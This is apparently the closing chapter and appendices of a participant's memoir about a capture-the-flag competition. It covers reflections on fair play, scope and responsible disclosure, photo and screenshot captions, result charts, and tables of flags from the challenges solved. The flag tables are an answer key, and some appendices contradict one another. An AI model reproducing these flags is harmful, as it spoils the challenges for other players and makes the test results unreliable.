The rules described StarQuest as a capacity-building opportunity, not simply a competition to win prizes. At the start of the day I read that as standard event wording. By the end of the day I understood it better, because that is actually what happened to me. I did not win a prize. I still came out of it with skills I did not have in the morning, especially in web exploitation, and with a clear list of what to practice next. That is the objective working as intended.

Learning and developing skills was the main lesson. Seven hours across cryptography, steganography, reverse engineering, networking, mobile security, forensics, web and OSINT showed me that my knowledge had gaps I could not see from teaching alone. Teaching a topic and solving it under time pressure are different things. I now know which topics I only understand in theory.

Following the rules whether monitored or not also mattered. Nobody was proctoring me individually. It would have been easy to ask someone for help, share answers, or look for flags outside the challenges. I did not, and not only because it was against the rules. If I had, the result would not have told me anything true about my own level, and the whole day would have been wasted.

Fair play and scope were practical lessons too. Only the provided challenges and targets were authorized, so that is where I stayed, even when a challenge instance was slow or a file looked broken. Attacking the platform or other players would not have been skill, it would have been cheating. When something looked wrong, the correct move was the support channel, the #tech-support channel on the competition Discord, not testing the platform itself. That is also how responsible disclosure works outside a CTF: report the problem through the proper channel, do not exploit it.

Individual accountability is the last one. The rules allowed tools, including the kind I mentioned in the Background chapter, but they also said each participant is responsible for their own submissions. That is how I treated it. I checked results before submitting, I decided which challenges to work on and when to stop, and the unsolved ones are mine to own as well. A tool can speed up research or scripting. It does not take responsibility for the answer. I do.

So the lesson I take from StarQuest is not only technical. Compete properly, stay in scope, report problems the right way, own your submissions, and treat the event as training.


# Appendix A — Flag Index


Every flag I actually have, in one place. FindMeMore and Heap Express aren't here because I don't have their flags saved anywhere; Danny's Secret isn't here because Danny won that one.

* Chimera Gate: got the flag out of the file; not sure I ever submitted it.


# Appendix B — Warm-up Flags


* Data Breach: submission unconfirmed.


## My Files


After the competition I dumped everything into one folder on my Desktop so future me wouldn't lose it: my writeups (Metabase, None Shall Pass, Mail Server, NovaCorp, Iron Monolith, Naval Struts, plus my running notes from the day), five screenshots I took right after close around 5:27–5:31 PM, the score charts, the Chemistry Teacher photos and working files, and the challenge zips. This book is basically me reading that folder back and remembering how it felt.


# Appendix C — Photos, Screenshots and Charts



## Photo Plates


This is the photo I stared at for hours. School on one side, checkerboard crosswalks, a white finned building, an old apartment with barred balconies, a fenced parking lot — and behind that little blue sign, the shop I had to name exactly.

Plate 1 — Wuchang St & Lane 39, Section 3, Minquan East Road, Zhongshan District, Taipei (25.0642907, 121.5425583). The shop behind the blue sign: BOSCH, all caps. “Bosch” got rejected.

About forty candidate corners in Taipei and Taichung died on Street View before this one matched, element by element. That list of wrong answers did as much work as the right one.

Plate 2 — Oliang. Part 1 of Chemistry Teacher was a dog. “Missing my best buddy Oliang back home” unlocked AJCCBC{0s1nt_tr4ck3r_

Plate 3 — The blue sign, native resolution. Still unreadable.

Plate 4 — The storefront behind it. Also unreadable.

No amount of zooming was going to invent letters that weren't in the pixels. The solve had to come from matching the corner itself, not reading the sign.

Plate 5 — Chimera Gate badge. Looks like a normal PNG; flag was in a ZIP glued on after image data ended.

Plate 6 — Broken_Header cat. Bit planes, LSB, steghide with thousands of passwords, dimension patching — nothing.

Plate 7 — Chemistry Teacher corner, wider: Wuchang St & Lane 39, Section 3, Minquan East Road, Taipei. BOSCH behind the blue sign.

Extra image from my book-images folder, kept with the plates.


## Screenshots


Screenshots I took in the minutes after 5 PM, while my brain was still buzzing. No cleanup — this is what the portal actually looked like.

5:27 PM — StarQuest landing page: Armstrong, NCSA, AJCCBC, JICA.

5:30 PM — Top of the scoreboard. Those 5,450s at the top? Respect.

5:30 PM — Scrolling down to find myself, highlighted, around 20th.

5:30 PM — My profile after close: 5,200 points, solve and category charts underneath.

5:31 PM — Whole challenge board, zoomed out. Danny's Secret still smug in there somewhere.


## Charts


Score over time — steady climb all day. Parking stuck challenges and moving on is what this curve looks like.

Category breakdown — pretty even across the board. Web was supposed to be my weak spot.

Solve percentages — 26 solves, 3 fails on my profile. The three that got away keep me honest.

Graphs don't show the cold coffee or the forty wrong street corners. But they show the shape of the day: keep moving, keep scoring, don't marry a stuck challenge.


# Closing


I went into the day planning to work straight through and solve as much as I could. I did not solve everything. Danny saw to that, and Broken_Header before him. But I solved enough, across enough categories, dead ends and all, that this stands as the best CTF day I've had: clean sweeps in five categories, forensics closed, web at 9 of 10, and a Taipei street corner identified from a photograph, a dog named Oliang, and a shop sign in all caps.

If you are one of my students reading this: the flags are not the point, and they never were. The point is the process that survives a challenge you have never seen — read literally, fingerprint cheaply, distrust decoys, corroborate twice, park what is blocked, and label what you know. Do that for seven hours and you will surprise yourself the way I surprised myself.

— Raphael Dale R. Ogbac (b0urbonn), Marinduque 19 December 2026

P.S. No hints were used for any of this. That was the deal I made with myself that morning, and I kept it — even when Danny was winning.


| Category | Result |

|---|---|

| Cryptography | 3/3 |

| Steganography | 3/3* |

| Reverse Engineering | 3/3 |

| Networking | 3/3 |

| Mobile Security | 3/3 |

| Forensics | 2/2 |

| Web Exploitation | 9/10 |


| Challenge | Category | Flag |

|---|---|---|

| SCADA Pulse | Crypto | AJCCBC{lc_prng_st4t3_r3c0v3ry-7d006fe85184fdb00350647e604acd3a} |

| Ticket Sentinel | Crypto | AJCCBC{gcm_f0rb1dd3n_gh4sh_k3y-c0df528bedafd8af5cb5a6e7cb78231b} |

| Echo KEM | Crypto | AJCCBC{lll_sh0rt_v3ct0r_lwe_brk-5a5c640312c6ee24db460c9dab89f99a} |

| Covert Pixel Dispatcher | Stego | AJCCBC{prng_p1x3l_m4tr1x-aa502a8afd103b526bf8d3f8a8a8f663} |

| Silent Resonance | Stego | AJCCBC{ultr4s0n1c_c0v3rt_str34m-7b946b9a3e02bc26d15e3d8e51b28257} |

| Chimera Gate* | Stego | AJCCBC{p0lygl0t_tr41l3r-331c8cea864a8b3fd46202c4b4137a15} |

| Bastion Sentinel | Rev | AJCCBC{b4st10n_st4t3_m4ch1n3-4d0fbd3cb08e31d445f5f3a8fa8ba8fb} |

| Spectre Core | Rev | AJCCBC{sp3ctr3_vm_d1s4ss3mbl3r-239e49647dcbff55196a86bd59272d1b} |

| Hyperion Aegis | Rev | AJCCBC{hyp3r10n_j1t_c0nstr41nts-cb7ea159e72dfa9a535bd140f02bffe6} |

| Beacon in the Dark | Net | AJCCBC{un3ncrypt3d_s3ns0r_chunk_str34m-69513bd5ab12f45abee69696c162b6e9} |

| Echoes of Exfiltration | Net | AJCCBC{dns_subd0m41n_c0v3rt_3xf1l-f346038e59d23622173734bc6312b5f9} |

| Silent Wire | Net | AJCCBC{grpc_pr0t0buf_http2_d1ss3ct-6d88331d45745e55d439f183cf09bcf7} |

| Shadow Courier | Mobile | AJCCBC{d33p_l1nk_dr0pp3r-f7e289bcabf53dbe35d152ada6d386a6} |

| Rogue MDM Core | Mobile | AJCCBC{jn1_sbox_ch3ck5um-7e750c1d7798b48ed0d4499c9467acaf} |

| Stealth DRM Guard | Mobile | AJCCBC{fr1da_unh00k_gu4rd-dede786c3f19938f9c9454ad1a8dcba8} |

| Sticky Fingers | Forensic | AJCCBC{usb_sn1ff_sh3llb4g-8e74997a1e763169d9d30fdf08f2f778} |

| Chronos Anomaly | Forensic | AJCCBC{mft_t1m3st0mp_4ds_hunt-faed7d39aa0e6c7222ce39fa48ef7f2f} |

| Mail Server | Web | AJCCBC{sm4rt3rm41l_4uth_byp4ss_cve_2026_23760_cve_2026_24423_rb4sh_pwn3d_wOul96xSpD4P2FA} |

| Metabase | Web | AJCCBC{m3t4b4s3_cve_2026_72898_sqli_cve_2026_59827_h2_rce_4tIq6vZKw99rTm6n} |

| Iron Monolith | Web | AJCCBC{d3stroy_3v1l_c0rp_w1th_p4r1ty_zjG0LrJS5Pd32jI8} |

| Naval Struts | Web | AJCCBC{struts2_s2_016_d3cl4ss1f13d_0gnl_rce_v4ult_X6zk4CUjS9c2kt2q} |

| NovaCorp Linked Pivot | Web | AJCCBC{n0v4c0rp_p4th_tr4v3rs4l_l1nk3d_mssql_xp_cmdsh3ll_tCGmaZ7LFEezJxsQ} |

| None Shall Pass | Web | AJCCBC{apache_mod_proxy_cve_2021_40438_jwt_none_alg_pwn3d_21XSl8GL1ddoBGkR} |

| The Chemistry Teacher | Web/OSINT | AJCCBC{0s1nt_tr4ck3r_ch3m1st_l0c4t3d_72BqhhrIYFEtxSTl} |


| December 13 challenge | Flag |

|---|---|

| Bylnk IoT App | flag{drp32k77.todoinfonet.com} |

| The_Key_is_in_the_Air | flag{SSL_Traf1c_D3crypt3d_Succ3ss} |

| Russian Doll | flag{You_Cracked_The_Pin_Armstrong} |

| Green vs Red | flag{RGB_1s_Not_Enough} |

| The_Artifact | flag{n3tw0rk_f0r3ns1cs_v3ry_n0isy} |

| Strings Attached | flag{Jimmy_Is_Really_Bad_At_OpSec} |

| String Theory | flag{strings_l0v3_TGHJHG78} |

| Where is Phil | flag{H3ader_1s_D3str0y3d} |

| SQLInjection_suggestion | CSG_FLAG{did_you_use_scapy?} |

| N3: Silent signals | CSG_FLAG{Y0u_N33d_T0_Parse_DNS_TTL} |

| Data Breach* | CSG_FLAG{https://youtu.be/wE11GYxsE7M} |